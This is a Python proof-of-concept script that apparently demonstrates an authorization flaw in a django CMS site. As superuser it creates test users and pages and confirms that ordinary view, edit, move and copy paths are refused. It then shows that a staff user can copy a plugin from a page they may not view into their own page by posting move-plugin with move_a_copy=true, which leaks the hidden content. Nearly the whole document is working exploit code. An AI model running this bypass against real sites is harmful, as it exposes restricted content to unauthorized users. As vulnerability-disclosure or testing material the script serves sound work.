"""Proof: a staff user who can edit only their own page can copy (and thus read) a plugin
from a page they may neither view nor edit, via move-plugin with move_a_copy=true.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import http.cookiejar, json, random, re, string, sys, urllib.error, urllib.parse, urllib.request
from html.parser import HTMLParser

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://127.0.0.1:8000'
PW = 'Local-test-only-0001!'
ADMIN_USER = 'siteadmin'          # superuser, used ONLY to set up test data
RND = ''.join(random.choice(string.ascii_lowercase) for _ in range(8))
SECRET = 'TOPSECRET-' + RND.upper()
# the same kind of rights the site gives its page editors (model permissions; page rights come from PagePermission)
WANTED_PERMS = {('notes', 'note', 'can add note'), ('notes', 'note', 'can change note'),
                ('notes', 'note', 'can delete note'), ('django cms', 'plugin', 'can add plugin'),
                ('django cms', 'plugin', 'can change plugin'), ('django cms', 'plugin', 'can delete plugin'),
                ('django cms', 'page', 'can add page'), ('django cms', 'page', 'can change page'),
                ('django cms', 'placeholder', 'can use structure mode')}


def fail(msg):
    print('FAIL:', msg)
    sys.exit(1)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


class Session:
    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar), NoRedirect)

    def csrf(self):
        for c in self.jar:
            if c.name == 'csrftoken':
                return c.value
        return ''

    def req(self, method, path, data=None):
        url = path if path.startswith('http') else BASE + path
        body = None
        headers = {'Referer': BASE + '/en/admin/'}
        if data is not None:
            body = urllib.parse.urlencode(data, doseq=True).encode()
            headers['Content-Type'] = 'application/x-www-form-urlencoded'
            headers['X-CSRFToken'] = self.csrf()
        r = urllib.request.Request(url, data=body, method=method, headers=headers)
        try:
            resp = self.op.open(r, timeout=60)
            return resp.status, resp.read().decode('utf-8', 'replace'), resp.headers
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode('utf-8', 'replace'), e.headers

    def get(self, path):
        return self.req('GET', path)

    def post(self, path, data):
        data = dict(data) if isinstance(data, dict) else list(data)
        if isinstance(data, dict):
            data.setdefault('csrfmiddlewaretoken', self.csrf())
        else:
            data.append(('csrfmiddlewaretoken', self.csrf()))
        return self.req('POST', path, data)

    def login(self, user):
        self.get('/en/admin/login/')
        st, _, h = self.post('/en/admin/login/?next=/en/admin/', {'username': user, 'password': PW, 'next': '/en/admin/'})
        st2, body, _ = self.get('/en/admin/')
        if st != 302 or st2 != 200:
            fail(f'login as {user} failed ({st}/{st2})')


class FormParser(HTMLParser):
    """Collects forms: list of dicts {fields: [(name, value)], selects: {name: [(value,label,selected)]}}"""
    def __init__(self):
        super().__init__()
        self.forms, self.cur, self.sel, self.opt, self.ta = [], None, None, None, None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == 'form':
            self.cur = {'id': a.get('id', ''), 'fields': [], 'selects': {}, 'checkboxes': set()}
            self.forms.append(self.cur)
        if self.cur is None:
            return
        if tag == 'input' and a.get('name'):
            t = a.get('type', 'text')
            if t in ('submit', 'button', 'file', 'image'):
                return
            if t == 'checkbox':
                self.cur['checkboxes'].add(a['name'])
            if t in ('checkbox', 'radio') and 'checked' not in a:
                return
            self.cur['fields'].append((a['name'], a.get('value', 'on' if t == 'checkbox' else '')))
        elif tag == 'select' and a.get('name'):
            self.sel = a['name']
            self.cur['selects'][self.sel] = []
        elif tag == 'option' and self.sel:
            self.opt = [a.get('value', ''), '', 'selected' in a]
            self.cur['selects'][self.sel].append(self.opt)
        elif tag == 'textarea' and a.get('name'):
            self.ta = [a['name'], '']
            self.cur['fields'].append(self.ta)

    def handle_data(self, data):
        if self.opt is not None:
            self.opt[1] += data
        if self.ta is not None:
            self.ta[1] += data

    def handle_endtag(self, tag):
        if tag == 'option':
            self.opt = None
        elif tag == 'select':
            self.sel = None
        elif tag == 'textarea':
            self.ta = None
        elif tag == 'form':
            self.cur = None


def get_form(html, must_have):
    p = FormParser()
    p.feed(html)
    for f in p.forms:
        names = {n for n, _ in f['fields']} | set(f['selects']) | f['checkboxes']
        if must_have in names:
            return f
    fail(f'form with field {must_have} not found')


def form_data(f, skip_prefix='__prefix__'):
    data = [(n, v) for n, v in f['fields'] if skip_prefix not in n]
    for name, opts in f['selects'].items():
        if skip_prefix in name:
            continue
        for v, _, sel in opts:
            if sel:
                data.append((name, v))
    return data


def set_field(data, name, values):
    data = [(n, v) for n, v in data if n != name]
    for v in (values if isinstance(values, list) else [values]):
        data.append((name, v))
    return data


def create_user(admin, username):
    st, _, h = admin.post('/en/admin/auth/user/add/', {'username': username, 'usable_password': 'true',
                                                      'password1': PW, 'password2': PW, '_continue': '1'})
    loc = h.get('Location', '') if h else ''
    m = re.search(r'/auth/user/(\d+)/change/', loc)
    if st != 302 or not m:
        fail(f'could not create user {username} ({st})')
    uid = m.group(1)
    st, html, _ = admin.get(f'/en/admin/auth/user/{uid}/change/')
    f = get_form(html, 'username')
    data = form_data(f)
    perm_ids = []
    for v, label, _ in f['selects']['user_permissions']:
        parts = tuple(x.strip().lower() for x in label.split('|'))
        if parts in WANTED_PERMS:
            perm_ids.append(v)
    if len(perm_ids) != len(WANTED_PERMS):
        fail(f'could not find model permissions (found {len(perm_ids)})')
    data = set_field(data, 'is_staff', 'on')
    data = set_field(data, 'user_permissions', perm_ids)
    data.append(('_continue', '1'))
    st, html, _ = admin.post(f'/en/admin/auth/user/{uid}/change/', data)
    if st != 302:
        fail(f'could not update user {username} ({st})')
    return uid


def create_page(admin, title, slug):
    st, html, _ = admin.get('/en/admin/cms/pagecontent/add/?language=en')
    f = get_form(html, 'slug')
    data = form_data(f)
    data = set_field(data, 'title', title)
    data = set_field(data, 'slug', slug)
    data.append(('_save', 'Save'))
    st, html, h = admin.post('/en/admin/cms/pagecontent/add/?language=en', data)
    if st not in (200, 302):
        fail(f'could not create page {slug} ({st})')
    # find the page content and page ids by previewing the page
    st, html, _ = admin.get(f'/en/{slug}/')
    st2, tree, _ = admin.get('/en/admin/cms/pagecontent/')
    return slug


def find_ids(admin, slug):
    """Return (page_content_ct, page_content_id, page_id) for a slug, discovered via the admin toolbar."""
    st, html, _ = admin.get(f'/en/{slug}/?toolbar_on')
    m = re.search(r'/admin/cms/placeholder/object/(\d+)/(?:edit|preview|structure)/(\d+)/', html)
    p = re.search(r'/admin/cms/page/(\d+)/advanced-settings/', html)
    if not (m and p):
        fail(f'could not discover ids for {slug}')
    return m.group(1), m.group(2), p.group(1)


def placeholder_id(sess, ct, pc_id):
    st, html, _ = sess.get(f'/en/admin/cms/placeholder/object/{ct}/structure/{pc_id}/')
    m = re.search(r'cms-placeholder-(\d+)', html)
    if st != 200 or not m:
        fail(f'no placeholder for pagecontent {pc_id} ({st})')
    return m.group(1)


def set_page_permission(admin, page_id, user_id, view_restriction):
    url = f'/en/admin/cms/page/{page_id}/advanced-settings/'
    st, html, _ = admin.get(url)
    f = get_form(html, 'pagepermission_set-TOTAL_FORMS')
    data = form_data(f)
    prefix = 'pagepermission_set' if view_restriction else 'pagepermission_set-2'
    n = int(dict(data)[f'{prefix}-TOTAL_FORMS'])
    data = set_field(data, f'{prefix}-TOTAL_FORMS', str(n + 1))
    row = {'id': '', 'page': page_id, 'user': user_id, 'group': '', 'grant_on': '5'}
    if view_restriction:
        row['can_view'] = 'True'
    else:
        row.update(can_add='on', can_change='on', can_delete='on', can_publish='on', can_move_page='on')
    for k, v in row.items():
        data.append((f'{prefix}-{n}-{k}', v))
    data.append(('_save', 'Save'))
    st, html, _ = admin.post(url, data)
    if st != 302:
        errs = re.findall(r'class="errorlist[^"]*"[^>]*>(.*?)</ul>', html, re.S)
        fail(f'could not set page permission on page {page_id} ({st}) {errs[:3]}')


def main():
    admin = Session()
    admin.login(ADMIN_USER)
    victim_name, attacker_name = 'owner_' + RND, 'attacker_' + RND
    victim_id = create_user(admin, victim_name)
    attacker_id = create_user(admin, attacker_name)
    secret_slug, own_slug = 'secret-' + RND, 'attacker-area-' + RND
    # on an empty site the first page becomes the home page (served at /en/); create a throwaway one first
    create_page(admin, 'Proof start ' + RND, 'proof-start-' + RND)
    create_page(admin, 'Secret ' + RND, secret_slug)
    create_page(admin, 'Attacker area ' + RND, own_slug)
    ct, secret_pc, secret_page = find_ids(admin, secret_slug)
    _, own_pc, own_page = find_ids(admin, own_slug)
    secret_ph = placeholder_id(admin, ct, secret_pc)
    placeholder_id(admin, ct, own_pc)
    # secret plugin on the secret page
    q = urllib.parse.urlencode({'placeholder_id': secret_ph, 'plugin_type': 'NotePlugin', 'plugin_language': 'en',
                                'plugin_position': '1', 'cms_path': f'/en/{secret_slug}/'})
    admin.get(f'/en/admin/cms/placeholder/add-plugin/?{q}')
    st, html, _ = admin.post(f'/en/admin/cms/placeholder/add-plugin/?{q}', {'body': SECRET, '_save': 'Save'})
    st, html, _ = admin.get(f'/en/admin/cms/placeholder/object/{ct}/structure/{secret_pc}/')
    plugins = re.findall(r'cms-plugin-(\d+)', html)
    if SECRET not in html or not plugins:
        fail('could not add the secret plugin')
    secret_plugin = plugins[0]
    # the secret page is viewable only by its owner; the attacker may edit only his own page
    set_page_permission(admin, secret_page, victim_id, view_restriction=True)
    set_page_permission(admin, own_page, attacker_id, view_restriction=False)
    print(f'setup: secret page {secret_page} (pagecontent {secret_pc}, placeholder {secret_ph}, plugin {secret_plugin}),'
          f' attacker page {own_page} (pagecontent {own_pc}), attacker user {attacker_name}')

    att = Session()
    att.login(attacker_name)
    own_ph = placeholder_id(att, ct, own_pc)      # attacker can open the structure of his own page

    # --- controls: the permission rules hold on the normal paths ---
    anon = Session()
    st, html, _ = anon.get(f'/en/{secret_slug}/')
    if SECRET in html:
        fail('control: anonymous could read the secret page')
    for mode in ('preview', 'edit', 'structure'):
        st, html, _ = att.get(f'/en/admin/cms/placeholder/object/{ct}/{mode}/{secret_pc}/')
        if SECRET in html:
            fail(f'control: attacker could read secret page via {mode}')
    st, html, _ = att.get(f'/en/{secret_slug}/')
    if SECRET in html:
        fail('control: attacker could read the secret page')
    print('control: attacker cannot view the secret page (public, preview, edit, structure):', st)
    st, html, _ = att.get(f'/en/admin/cms/placeholder/edit-plugin/{secret_plugin}/?cms_path=/en/{own_slug}/')
    if st == 200 and SECRET in html:
        fail('control: attacker could open the secret plugin')
    print('control: edit-plugin on the secret plugin ->', st)
    cms = urllib.parse.quote(f'/en/{own_slug}/')
    st, html, _ = att.post(f'/en/admin/cms/placeholder/move-plugin/?cms_path={cms}',
                           {'plugin_id': secret_plugin, 'placeholder_id': own_ph, 'target_language': 'en',
                            'target_position': '1'})
    if st != 403 or SECRET in html:
        fail(f'control: plain move of the secret plugin was not refused ({st})')
    print('control: moving the secret plugin into own page ->', st)
    st, html, _ = att.post(f'/en/admin/cms/placeholder/copy-plugins/?cms_path={cms}',
                           {'source_placeholder_id': secret_ph, 'source_plugin_id': secret_plugin,
                            'source_language': 'en', 'target_language': 'en', 'target_placeholder_id': own_ph})
    if st != 403 or SECRET in html:
        fail(f'control: copy-plugins of the secret plugin was not refused ({st})')
    print('control: copy-plugins from the secret placeholder ->', st)
    st, html, _ = att.get(f'/en/admin/cms/placeholder/object/{ct}/preview/{own_pc}/')
    if SECRET in html:
        fail('control: secret already on attacker page')

    # --- the gap: "paste" (move_a_copy) of an arbitrary plugin id, not from the attacker's clipboard ---
    st, html, _ = att.post(f'/en/admin/cms/placeholder/move-plugin/?cms_path={cms}',
                           {'plugin_id': secret_plugin, 'placeholder_id': own_ph, 'target_language': 'en',
                            'target_position': '1', 'move_a_copy': 'true'})
    print('gap: move-plugin with move_a_copy=true ->', st, '| secret in response:', SECRET in html)
    st2, page_html, _ = att.get(f'/en/admin/cms/placeholder/object/{ct}/preview/{own_pc}/')
    leaked = SECRET in page_html
    print('gap: secret now rendered on the attacker\'s own page:', leaked)
    if st == 200 and leaked:
        print('PROOF: OK')
        sys.exit(0)
    fail('gap not shown')


if __name__ == '__main__':
    main()
